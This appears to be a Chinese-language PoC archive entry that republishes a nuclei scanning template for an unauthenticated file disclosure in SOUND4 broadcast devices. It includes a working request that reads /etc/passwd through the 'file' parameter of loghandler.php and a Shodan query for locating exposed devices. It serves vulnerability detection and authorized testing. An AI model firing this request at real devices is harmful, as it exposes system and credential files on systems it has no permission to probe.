---
title: 'sound4-file-disclosure: SOUND4 IMPACT/FIRST/PULSE/Eco <=2.x (PHPTail) Unauthenticated File Disclosure'
cve: ''
severity: 中危
type: ''
vendor: ''
product: sound4
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sound4-file-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/sZtT9kW5kMoKxFU4JFP7JvJBf-RVOv4-qyqjpvqCXpISo72tQ9tR1WbwUQhmGnLgHlou78Yec7zU0jMGNMyvoTQx0M1Y270vTmabrF5_DG0HUO5dzY1e2kDSpbVHvJgK_jLLtzZE03KFNZeihNLI3GU8A27c
references:
- https://www.vulncheck.com/advisories/sound-impactfirstpulseeco-x-unauthenticated-file-disclosure-vulnerability
- https://github.com/advisories/GHSA-7h43-qx63-fwcr
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/sound4-file-disclosure.yaml
- https://forum.it.mk/threads/sound4-impact-first-pulse-eco-2-x-phptail-unauthenticated-file-disclosure.82658/
- https://packetstormsecurity.com/files/170263/SOUND4-IMPACT-FIRST-PULSE-Eco-2.x-Unauthenticated-File-Disclosure.html
- https://s4e.io/tools/sound4-impact-first-pulse-eco-arbitrary-file-disclosure
- https://www.zeroscience.mk/en/vulnerabilities/ZSL-2022-5736.php
- https://nvd.nist.gov/vuln/detail/CVE-2022-50788
- https://app.opencve.io/cve/?product=impact&vendor=sound4
- https://cve.imfht.com/intel/533401?lang=en
---

# sound4-file-disclosure: SOUND4 IMPACT/FIRST/PULSE/Eco <=2.x (PHPTail) Unauthenticated File Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/sZtT9kW5kMoKxFU4JFP7JvJBf-RVOv4-qyqjpvqCXpISo72tQ9tR1WbwUQhmGnLgHlou78Yec7zU0jMGNMyvoTQx0M1Y270vTmabrF5_DG0HUO5dzY1e2kDSpbVHvJgK_jLLtzZE03KFNZeihNLI3GU8A27c) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：sound4
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The application suffers from an unauthenticated file disclosure vulnerability. Using the 'file' GET parameter attackers can disclose arbitrary files on the affected device and disclose sensitive and system information.

## PoC

```yaml
id: sound4-file-disclosure

info:
  name: SOUND4 IMPACT/FIRST/PULSE/Eco <=2.x (PHPTail) Unauthenticated File Disclosure
  author: arafatansari
  severity: medium
  description: |
    The application suffers from an unauthenticated file disclosure vulnerability. Using the 'file' GET parameter attackers can disclose arbitrary files on the affected device and disclose sensitive and system information.
  reference:
    - https://packetstormsecurity.com/files/170263/SOUND4-IMPACT-FIRST-PULSE-Eco-2.x-Unauthenticated-File-Disclosure.html
    - https://www.zeroscience.mk/en/vulnerabilities/ZSL-2022-5736.php
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.html:"SOUND4"
  tags: packetstorm,lfi,sound4,unauth,disclosure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/cgi-bin/loghandler.php?ajax=251&file=/mnt/old-root/etc/passwd"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:[x*]:0:0"

      - type: status
        status:
          - 200
# digest: 4a0a004730450220199bd58e40a096a70c1d98d1bfd6b16ba14a163bbe821b7eaf42063f7447af4d022100f5c6e533ee44d3f8e5923803091dceccd2c5275ec191272fe9cdeffe51fa18a8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_sound4-file-disclosure-sound4-impact-first-pulse-eco-2-x-phptail-unauthenticated-file-disc.yaml`](../../pocs/2025/2025_sound4-file-disclosure-sound4-impact-first-pulse-eco-2-x-phptail-unauthenticated-file-disc.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sound4-file-disclosure.yaml
- https://www.vulncheck.com/advisories/sound-impactfirstpulseeco-x-unauthenticated-file-disclosure-vulnerability
- https://github.com/advisories/GHSA-7h43-qx63-fwcr
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/sound4-file-disclosure.yaml
- https://forum.it.mk/threads/sound4-impact-first-pulse-eco-2-x-phptail-unauthenticated-file-disclosure.82658/
- https://packetstormsecurity.com/files/170263/SOUND4-IMPACT-FIRST-PULSE-Eco-2.x-Unauthenticated-File-Disclosure.html
- https://s4e.io/tools/sound4-impact-first-pulse-eco-arbitrary-file-disclosure
- https://www.zeroscience.mk/en/vulnerabilities/ZSL-2022-5736.php
- https://nvd.nist.gov/vuln/detail/CVE-2022-50788
- https://app.opencve.io/cve/?product=impact&vendor=sound4
- https://cve.imfht.com/intel/533401?lang=en
